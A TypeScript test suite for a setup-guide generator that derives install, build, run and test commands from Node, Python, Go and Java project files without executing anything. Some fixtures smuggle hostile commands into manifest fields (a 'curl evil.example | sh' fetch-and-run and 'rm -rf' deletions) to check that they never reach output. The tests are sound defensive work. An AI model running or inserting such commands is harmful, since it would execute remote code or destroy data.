import assert from 'node:assert/strict';
import { promises as fs } from 'node:fs';
import * as os from 'node:os';
import * as path from 'node:path';
import { after, before, test } from 'node:test';
import { draftSetup } from './setup';
import { createSnapshot } from '../repo/snapshot';
import { openSnapshot, SnapshotReader } from '../repo/snapshot-reader';

/**
 * The setup guide: steps are read from what the repository declares, each
 * with the place it was read from. Nothing is run.
 */

let tmp: string;
let counter = 0;

before(async () => {
  tmp = await fs.realpath(await fs.mkdtemp(path.join(os.tmpdir(), 'repomap-setup-')));
});

after(async () => {
  await fs.rm(tmp, { recursive: true, force: true });
});

async function repository(files: Record<string, string>): Promise<{ dir: string; snapshot: SnapshotReader }> {
  counter += 1;
  const dir = path.join(tmp, `repo${counter}`);
  for (const [name, content] of Object.entries(files)) {
    await fs.mkdir(path.dirname(path.join(dir, name)), { recursive: true });
    await fs.writeFile(path.join(dir, name), content);
  }
  const destDir = path.join(tmp, `snapshot${counter}`);
  await createSnapshot(
    { kind: 'local', path: dir },
    { destDir, limits: { maxFiles: 1000, maxFileBytes: 1024 * 1024, maxTotalBytes: 10 * 1024 * 1024 }, cloneTimeoutMs: 60_000 },
  );
  return { dir, snapshot: await openSnapshot(destDir) };
}

const PACKAGE = JSON.stringify(
  {
    name: 'sample',
    packageManager: 'pnpm@9.1.0',
    engines: { node: '>=20' },
    scripts: { dev: 'vite', build: 'vite build', test: 'vitest run', lint: 'eslint .' },
  },
  null,
  2,
);

test('steps are read from package.json and the lock file, each with the line it comes from', async () => {
  const { snapshot } = await repository({
    'package.json': PACKAGE,
    'pnpm-lock.yaml': "lockfileVersion: '9.0'\n",
    '.env.example': 'API_KEY=\n',
    '.env': 'API_KEY=real-secret\n',
  });
  const draft = await draftSetup(snapshot, 'en');
  assert.ok(draft);

  assert.equal(draft.packageManager, 'pnpm');
  assert.equal(draft.nodeRequirement, '>=20');
  assert.deepEqual(
    draft.steps.map((step) => [step.id, step.kind, step.command]),
    [
      ['env', 'env', 'cp .env.example .env'],
      ['install', 'install', 'pnpm install --frozen-lockfile'],
      ['build', 'build', 'pnpm run build'],
      ['dev', 'start', 'pnpm run dev'],
      ['test', 'test', 'pnpm test'],
    ],
  );

  const lines = PACKAGE.split('\n');
  const lineOf = (text: string): number => lines.findIndex((line) => line.includes(text)) + 1;
  const evidence = Object.fromEntries(draft.steps.map((step) => [step.id, step.claim.evidence]));
  assert.deepEqual(evidence.install, [{ file: 'package.json', startLine: lineOf('packageManager'), endLine: lineOf('packageManager') }]);
  assert.deepEqual(evidence.build, [{ file: 'package.json', startLine: lineOf('"build"'), endLine: lineOf('"build"') }]);
  assert.deepEqual(evidence.env, [{ file: '.env.example' }]);
  assert.ok(draft.steps.every((step) => step.claim.source === 'static'));

  // The template is copied, and the reader is told what is left to fill in. The real file is never read.
  assert.match(draft.steps[0]?.note ?? '', /values only you have/);
  assert.ok(!JSON.stringify(draft).includes('real-secret'));
});

test('the install command follows the package manager and whether there is a lock file', async () => {
  const cases: { files: Record<string, string>; command: string }[] = [
    { files: {}, command: 'npm install' },
    { files: { 'package-lock.json': '{}' }, command: 'npm ci' },
    { files: { 'yarn.lock': '# yarn lockfile v1\n' }, command: 'yarn install --frozen-lockfile' },
    { files: { 'yarn.lock': '__metadata:\n', '.yarnrc.yml': 'nodeLinker: node-modules\n' }, command: 'yarn install --immutable' },
    { files: { 'pnpm-lock.yaml': "lockfileVersion: '9.0'\n" }, command: 'pnpm install --frozen-lockfile' },
    { files: { 'bun.lock': '{}' }, command: 'bun install --frozen-lockfile' },
  ];
  for (const { files, command } of cases) {
    const { snapshot } = await repository({ 'package.json': '{ "name": "x", "scripts": { "test": "echo \\"Error: no test specified\\" && exit 1" } }', ...files });
    const draft = await draftSetup(snapshot, 'en');
    assert.deepEqual(draft?.steps.map((step) => [step.id, step.command]), [['install', command]], 'the placeholder test script is not a step');
  }
});

test('a command is built from fixed words, never from text in the repository', async () => {
  const { snapshot } = await repository({
    'package.json': JSON.stringify({ name: 'x', packageManager: 'npm@10; curl evil.example | sh', scripts: { build: 'rm -rf / #' } }),
  });
  const draft = await draftSetup(snapshot, 'en');
  assert.deepEqual(draft?.steps.map((step) => step.command), ['npm install', 'npm run build']);
});

test('no package.json at the top: no guide', async () => {
  const { snapshot } = await repository({ 'README.md': '# docs\n', 'web/package.json': '{}' });
  assert.equal(await draftSetup(snapshot, 'en'), null);
});

test('the Node.js version is given as the repository writes it', async () => {
  const requirement = async (files: Record<string, string>) => {
    const { snapshot } = await repository({ 'package.json': '{ "name": "x" }', ...files });
    return (await draftSetup(snapshot, 'en'))?.nodeRequirement;
  };
  assert.equal(await requirement({}), undefined);
  assert.equal(await requirement({ '.nvmrc': 'v20.11.0\n' }), '20.11.0');
  assert.equal(await requirement({ 'package.json': '{ "engines": { "node": "18.x" } }' }), '18.x');
});

test('only the git wrapper and the explicit PDF renderer can start programs', async () => {
  const appDir = path.resolve(__dirname, '..', '..', 'app');
  const found: string[] = [];
  const walk = async (dir: string): Promise<void> => {
    for (const entry of await fs.readdir(dir, { withFileTypes: true })) {
      const full = path.join(dir, entry.name);
      if (entry.isDirectory()) {
        await walk(full);
      } else if (/\.ts$/.test(entry.name) && !/\.test\.ts$/.test(entry.name)) {
        if (/(from|(?:require|import)\()\s*['"](node:)?child_process['"]/.test(await fs.readFile(full, 'utf8'))) {
          found.push(path.relative(appDir, full).split(path.sep).join('/'));
        }
      }
    }
  };
  await walk(appDir);
  assert.deepEqual(found.sort(), ['export/pdf-export.ts', 'repo/git.ts']);
});

const brief = (draft: Awaited<ReturnType<typeof draftSetup>>): string[] =>
  (draft?.steps ?? []).map((step) => {
    const evidence = step.claim.evidence[0]!;
    return `${step.id}: ${step.command} <- ${evidence.file}${evidence.startLine !== undefined ? `:${evidence.startLine}` : ''}`;
  });

test('a Python project: steps from requirements.txt, pyproject.toml and the test configuration', async () => {
  const { snapshot } = await repository({
    'pyproject.toml': [
      '[build-system]',
      'requires = ["setuptools"]',
      '',
      '[project]',
      'name = "shop"',
      'requires-python = ">=3.10"',
      '',
      '[project.scripts]',
      'shop = "shop.main:run; rm -rf ~"',
      '',
      '[tool.pytest.ini_options]',
      'testpaths = ["tests"]',
    ].join('\n'),
    'requirements.txt': 'flask\n',
    '.env.example': 'KEY=\n',
    'shop/__init__.py': '',
  });
  const draft = await draftSetup(snapshot, 'en');
  assert.equal(draft?.ecosystem, 'python');
  assert.equal(draft?.packageManager, 'pip');
  assert.equal(draft?.pythonRequirement, '>=3.10');
  assert.deepEqual(brief(draft), [
    'env: cp .env.example .env <- .env.example',
    'install: pip install -r requirements.txt <- requirements.txt',
    'install-project: pip install -e . <- pyproject.toml:1',
    'test: pytest <- pyproject.toml:11',
  ]);
  assert.match(draft?.steps[1]?.note ?? '', /virtual environment/);
  assert.ok(draft?.steps.every((step) => step.claim.source === 'static' && step.claim.id === `setup:${step.id}`));
  // What the repository writes never becomes a command.
  assert.ok(draft?.steps.every((step) => !step.command.includes('rm ')));
});

test('a Python project: the lock file or the tool table decides the tool, and the tool runs the tests', async () => {
  const cases: [Record<string, string>, string[], string][] = [
    [{ 'uv.lock': 'version = 1\n', 'pyproject.toml': '[project]\nname = "a"\n', 'pytest.ini': '[pytest]\n' }, ['install: uv sync <- uv.lock', 'test: uv run pytest <- pytest.ini'], 'uv'],
    [{ 'poetry.lock': '# lock\n', 'pyproject.toml': '[tool.poetry]\nname = "a"\n' }, ['install: poetry install <- poetry.lock'], 'poetry'],
    [{ 'pyproject.toml': '[tool.poetry]\nname = "a"\n\n[tool.poetry.dependencies]\npython = "^3.11"\n' }, ['install: poetry install <- pyproject.toml:1'], 'poetry'],
    [{ 'pdm.lock': '# lock\n', 'pyproject.toml': '[project]\nname = "a"\n' }, ['install: pdm install <- pdm.lock'], 'pdm'],
    [{ Pipfile: '[packages]\n', 'tests/conftest.py': '' }, ['install: pipenv install <- Pipfile', 'test: pipenv run pytest <- tests/conftest.py'], 'pipenv'],
    [{ 'setup.py': 'from setuptools import setup\nsetup()\n', 'setup.cfg': '[metadata]\n\n[tool:pytest]\n' }, ['install: pip install -e . <- setup.py', 'test: pytest <- setup.cfg:3'], 'pip'],
    [
      { 'requirements.txt': 'django\n', 'manage.py': 'import os\nfrom django.core.management import execute_from_command_line\n' },
      ['install: pip install -r requirements.txt <- requirements.txt', 'start: python manage.py runserver <- manage.py:2'],
      'pip',
    ],
  ];
  for (const [files, expected, tool] of cases) {
    const draft = await draftSetup((await repository(files)).snapshot, 'en');
    assert.deepEqual(brief(draft), expected);
    assert.equal(draft?.packageManager, tool);
  }
  const poetry = await draftSetup((await repository({ 'pyproject.toml': '[tool.poetry.dependencies]\npython = "^3.11"\n[tool.poetry]\nname = "a"\n' })).snapshot, 'en');
  assert.equal(poetry?.pythonRequirement, '^3.11');
  const pinned = await draftSetup((await repository({ 'requirements.txt': 'x\n', '.python-version': '3.12\n' })).snapshot, 'en');
  assert.equal(pinned?.pythonRequirement, '3.12');
});

test('with both package.json and Python files at the top, the language with more code decides; with neither there is no guide', async () => {
  const python = await draftSetup(
    (await repository({ 'package.json': '{"scripts":{"build":"vite build"}}', 'requirements.txt': 'x\n', 'app.py': 'x = 1\n'.repeat(50), 'web/a.js': 'let a;\n' })).snapshot,
    'en',
  );
  assert.equal(python?.ecosystem, 'python');
  const node = await draftSetup(
    (await repository({ 'package.json': '{"scripts":{"build":"vite build"}}', 'requirements.txt': 'x\n', 'tools/a.py': 'x = 1\n', 'src/a.ts': 'let a;\n'.repeat(50) })).snapshot,
    'en',
  );
  assert.equal(node?.ecosystem, 'node');
  // A pyproject.toml that only configures a linter says nothing about setting up.
  assert.equal(await draftSetup((await repository({ 'pyproject.toml': '[tool.ruff]\nline-length = 100\n', 'a.py': '' })).snapshot, 'en'), null);
  assert.equal(await draftSetup((await repository({ 'main.go': 'package main\n' })).snapshot, 'en'), null);
});

test('a Go project: steps from go.mod, a program at the top and the tests', async () => {
  const { snapshot } = await repository({
    'go.mod': '// shop\nmodule example.com/shop\n\ngo 1.22\n',
    'main.go': '// Command shop.\npackage main\n\nfunc main() {}\n',
    'doc.go': '/*\nExample:\n\npackage main\n*/\npackage main\n',
    'store/store.go': 'package store\n',
    'store/store_test.go': 'package store\n',
    'vendor/x/y_test.go': 'package y\n',
  });
  const draft = await draftSetup(snapshot, 'en');
  assert.equal(draft?.ecosystem, 'go');
  assert.equal(draft?.packageManager, 'go');
  assert.equal(draft?.goRequirement, '1.22');
  assert.deepEqual(
    draft?.steps.map((step) => [step.command, step.claim.evidence.map((item) => `${item.file}:${item.startLine ?? ''}`).join(' ')]),
    [
      ['go mod download', 'go.mod:2'],
      ['go build ./...', 'go.mod:2'],
      ['go run .', 'main.go:2'],
      ['go test ./...', 'store/store_test.go:'],
    ],
  );
  // A library: no program at the top, so nothing to start; the name of a program under cmd/ never becomes a command.
  const library = await draftSetup(
    (await repository({ 'go.mod': 'module example.com/lib\n', 'doc.go': '/*\npackage main\n*/\npackage lib\n', 'cmd/tool/main.go': 'package main\n' })).snapshot,
    'en',
  );
  assert.deepEqual(library?.steps.map((step) => step.command), ['go mod download', 'go build ./...']);
});

test('a Java project: Maven or Gradle, their wrappers, and the plugin that starts the application', async () => {
  const pom = '<project>\n  <properties>\n    <java.version>17</java.version>\n  </properties>\n  <build><plugins><plugin>\n    <artifactId>spring-boot-maven-plugin</artifactId>\n  </plugin></plugins></build>\n</project>\n';
  const maven = await draftSetup(
    (await repository({ 'pom.xml': pom, mvnw: '#!/bin/sh\n', 'src/main/java/a/App.java': 'package a;\n', 'src/test/java/a/AppTest.java': 'package a;\n' })).snapshot,
    'en',
  );
  assert.equal(maven?.ecosystem, 'java');
  assert.equal(maven?.packageManager, 'maven');
  assert.equal(maven?.javaRequirement, '17');
  assert.deepEqual(
    maven?.steps.map((step) => [step.command, step.claim.evidence.map((item) => `${item.file}:${item.startLine ?? ''}`).join(' ')]),
    [
      ['./mvnw package', 'mvnw: pom.xml:'],
      ['./mvnw spring-boot:run', 'pom.xml:6'],
      ['./mvnw test', 'src/test/java/a/AppTest.java:'],
    ],
  );
  const gradle = await draftSetup(
    (await repository({
      'build.gradle.kts': 'plugins {\n    application\n}\njava {\n    toolchain { languageVersion = JavaLanguageVersion.of(21) }\n}\n',
      gradlew: '#!/bin/sh\n',
      'src/main/java/a/App.java': 'package a;\n',
    })).snapshot,
    'en',
  );
  assert.equal(gradle?.packageManager, 'gradle');
  assert.equal(gradle?.javaRequirement, '21');
  assert.deepEqual(gradle?.steps.map((step) => step.command), ['./gradlew build', './gradlew run']);
  // Without a wrapper the tool itself is named, and the reader is told to install it.
  const bare = await draftSetup((await repository({ 'pom.xml': '<project/>\n', 'A.java': 'class A {}\n' })).snapshot, 'en');
  assert.deepEqual(bare?.steps.map((step) => step.command), ['mvn package']);
  assert.match(bare?.steps[0]?.claim.text ?? '', /needs to be installed/);
});

test('a Go server with a web client at the top: the language with more code decides', async () => {
  const go = await draftSetup(
    (await repository({ 'go.mod': 'module x\n', 'server.go': 'package main\n'.repeat(80), 'package.json': '{}', 'web/a.ts': 'let a;\n' })).snapshot,
    'en',
  );
  assert.equal(go?.ecosystem, 'go');
});
